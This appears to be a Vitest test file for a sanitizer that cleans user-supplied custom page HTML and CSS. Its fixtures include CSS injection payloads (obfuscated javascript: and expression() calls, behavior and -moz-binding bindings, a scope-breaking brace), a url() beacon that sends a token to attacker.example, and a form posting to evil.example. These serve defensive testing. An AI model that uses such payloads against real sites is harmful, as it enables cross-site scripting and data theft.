import { describe, expect, it } from 'vitest';
import {
  parseCustomPageSource,
  renderCustomPageHtml,
  sanitizeCustomPageCss,
  scopeCustomPageCss,
} from '@/utils/custom-page-source.js';

describe('parseCustomPageSource', () => {
  it('extracts body and style from full html document', () => {
    const parsed = parseCustomPageSource(
      `<!DOCTYPE html><html><head><title>Demo</title><meta name="description" content="demo description"><style>body{background:#000}.box{color:#fff}</style></head><body id="app-root"><div class="box">hello</div><script src="https://cdn.example.com/jquery.js"></script><script>console.log(1)</script></body></html>`,
    );

    expect(parsed.title).toBe('Demo');
    expect(parsed.description).toBe('demo description');
    expect(parsed.stylesheets).toEqual([]);
    expect(parsed.scripts).toHaveLength(2);
    expect(parsed.scripts[0].src).toBe('https://cdn.example.com/jquery.js');
    expect(parsed.scripts[1].content).toContain('console.log(1)');
    expect(parsed.html).toContain('custom-page-body');
    expect(parsed.html).toContain('id="app-root"');
    expect(parsed.html).toContain('<div class="box">hello</div>');
    expect(parsed.html).not.toContain('<script');
    expect(parsed.css).not.toContain('@import');
    expect(parsed.css).not.toContain('cdn.example.com');
    expect(parsed.css).toContain('.custom-page-body{background:#000}');
    expect(parsed.css).toContain('.box{color:#fff}');
  });

  it('keeps fragment html usable while extracting style tags', () => {
    const parsed = parseCustomPageSource('<style>.a{color:red}</style><section class="a">x</section>');

    expect(parsed.html).toContain('<section class="a">x</section>');
    expect(parsed.css).toContain('.a{color:red}');
  });

  it('strips @import and dangerous script vectors from custom CSS', () => {
    const dirty = [
      '@import url("https://evil.example/a.css");',
      '@IMPORT "https://evil.example/b.css";',
      '.x { background: url(java/*comment*/script:alert(1)); width: ex/*1*/pression(alert(2)); color: #111; }',
      '.y { behavior: url(xss.htc); -moz-binding: url(xss.xml#x); }',
    ].join('\n');

    const cleaned = sanitizeCustomPageCss(dirty);
    expect(cleaned).not.toMatch(/@import/i);
    expect(cleaned).not.toMatch(/javascript:/i);
    expect(cleaned).not.toMatch(/expression\s*\(/i);
    expect(cleaned).not.toMatch(/behavior\s*:/i);
    expect(cleaned).not.toMatch(/-moz-binding\s*:/i);
    expect(cleaned).toContain('color: #111;');
  });

  it('blocks external network url() beacons and @font-face in custom CSS and wraps with @scope', () => {
    const css = [
      '@font-face { font-family: Evil; src: url("https://evil.example/leak.woff2"); }',
      '.leak { background-image: url("https://attacker.example/collect?token=1"); }',
      '.local { background-image: url("/icons/logo.png"); }',
      '.inline-img { background-image: url("data:image/png;base64,AAAA"); }',
      '} body { background: red; }',
    ].join('\n');

    const cleaned = sanitizeCustomPageCss(css);
    expect(cleaned).not.toContain('@font-face');
    expect(cleaned).not.toContain('attacker.example');
    expect(cleaned).toContain('url("/icons/logo.png")');
    expect(cleaned).toContain('url("data:image/png;base64,AAAA")');

    const scoped = scopeCustomPageCss(css, '.custom-public-renderer');
    expect(scoped.startsWith('@scope (.custom-public-renderer) {')).toBe(true);
    expect(scoped.endsWith('}')).toBe(true);
  });

  it('preserves literal $ sequences in renderCustomPageHtml textVars and strips forms/inputs/dom-clobbering', () => {
    const html =
      '<h1>{{ title }}</h1><form action="https://evil.example"><input name="x"></form><a id="location" name="body" href="https://example.com" target="other">link</a>{{ profiles }}';
    const out = renderCustomPageHtml(html, { title: 'Price $& $$ $1' });
    expect(out).toContain('Price $&amp; $$ $1');
    expect(out).not.toContain('<form');
    expect(out).not.toContain('<input');
    expect(out).toContain('id="user-content-location"');
    expect(out).not.toContain('name="body"');
    expect(out).toContain('rel="noopener noreferrer"');
    expect(out).toContain('data-slot="profiles"');
  });
});
